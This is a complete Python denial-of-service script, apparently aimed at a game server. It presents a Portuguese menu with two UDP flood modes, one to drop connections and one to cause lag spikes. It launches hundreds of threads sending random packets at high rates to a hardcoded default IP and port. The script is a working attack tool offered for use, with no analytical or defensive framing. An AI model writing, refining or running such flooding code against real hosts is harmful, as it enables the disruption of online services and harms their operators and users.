#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# macabro_kill.py – MACABRO DEV 2025

import os, sys, socket, threading, time, random, argparse, subprocess

BANNER = """
\033[91m
 ███▄ ▄███▓ ▄▄▄       ██▓ ███▄    █  ██▓ ▄████▄   ██ ▄█▀
▓██▒▀█▀ ██▒▒████▄    ▓██▒ ██ ▀█   █ ▓██▒▒██▀ ▀█   ██▄█▒ 
▓██    ▓██░▒██  ▀█▄  ▒██▒▓██  ▀█ ██▒▒██▒▒▓█    ▄ ▓███▄░ 
▒██    ▒██ ░██▄▄▄▄██ ░██░▓██▒  ▐▌██▒░██░▒▓▓▄ ▄██▒▓██ █▄ 
▒██▒   ░██▒ ▓█   ▓██▒░██░▒██░   ▓██░░██░▒ ▓███▀ ░▒██▒ █▄
░ ▒░   ░  ░ ▒▒   ▓▒█░░▓  ░ ▒░   ▒ ▒ ░▓  ░ ░▒ ▒  ░▒ ▒▒ ▓▒
░  ░      ░  ▒   ▒▒ ░ ▒ ░░ ░░   ░ ▒░ ▒ ░  ░  ▒   ░ ░▒ ▒░
░      ░     ░   ▒    ▒ ░   ░   ░ ░  ▒ ░░        ░ ░░ ░ 
       ░         ░  ░ ░           ░  ░  ░ ░      ░  ░   
                                         ░                
\033[0m
"""

TARGET_IP   = "145.92.202.87"
TARGET_PORT = 10015
IFACE       = "wlan0"

def clear():
    os.system("clear")

def banner():
    print(BANNER)
    time.sleep(2)
    clear()

def root_udp_raw():
    os.system("shizuku --grant-termux >/dev/null 2>&1")
    return socket.socket(socket.AF_INET, socket.SOCK_DGRAM)

def udp_flood(ip, port, rate, size):
    sock = root_udp_raw()
    payload = random.randbytes(size)
    while True:
        try:
            sock.sendto(payload, (ip, port))
            time.sleep(1/rate)
        except:
            break

def udp_lag(ip, port, burst, interval):
    sock = root_udp_raw()
    payload = random.randbytes(1200)
    while True:
        for _ in range(burst):
            sock.sendto(payload, (ip, port))
        time.sleep(interval/1000)

def menu():
    while True:
        clear()
        print("\033[96m[1] DDoS Normal (derruba conexão)\033[0m")
        print("\033[93m[2] DDoS Lag (spikes de lag)\033[0m")
        print("\033[91m[0] Sair\033[0m")
        opt = input("\nMACABRO DEV > ")
        if opt == "1":
            ip   = input("IP (padrão 145.92.202.87): ") or TARGET_IP
            port = int(input("Porta (padrão 10015): ") or TARGET_PORT)
            thr  = int(input("Threads (padrão 256): ") or 256)
            rate = int(input("Pacotes/seg (padrão 15000): ") or 15000)
            for _ in range(thr):
                threading.Thread(target=udp_flood, args=(ip, port, rate, 1472), daemon=True).start()
            print("\033[92m[+] DDoS Normal iniciado...\033[0m")
            input("\nPressione ENTER para voltar ao menu...")
        elif opt == "2":
            ip   = input("IP (padrão 145.92.202.87): ") or TARGET_IP
            port = int(input("Porta (padrão 10015): ") or TARGET_PORT)
            thr  = int(input("Threads (padrão 128): ") or 128)
            burst= int(input("Burst size (padrão 5000): ") or 5000)
            intv = int(input("Intervalo ms (padrão 25): ") or 25)
            for _ in range(thr):
                threading.Thread(target=udp_lag, args=(ip, port, burst, intv), daemon=True).start()
            print("\033[92m[+] DDoS Lag iniciado...\033[0m")
            input("\nPressione ENTER para voltar ao menu...")
        elif opt == "0":
            print("\033[91m[!] Saindo...\033[0m")
            sys.exit()
        else:
            print("\033[91m[!] Opção inválida!\033[0m")
            time.sleep(1)

if __name__ == "__main__":
    banner()
    menu()
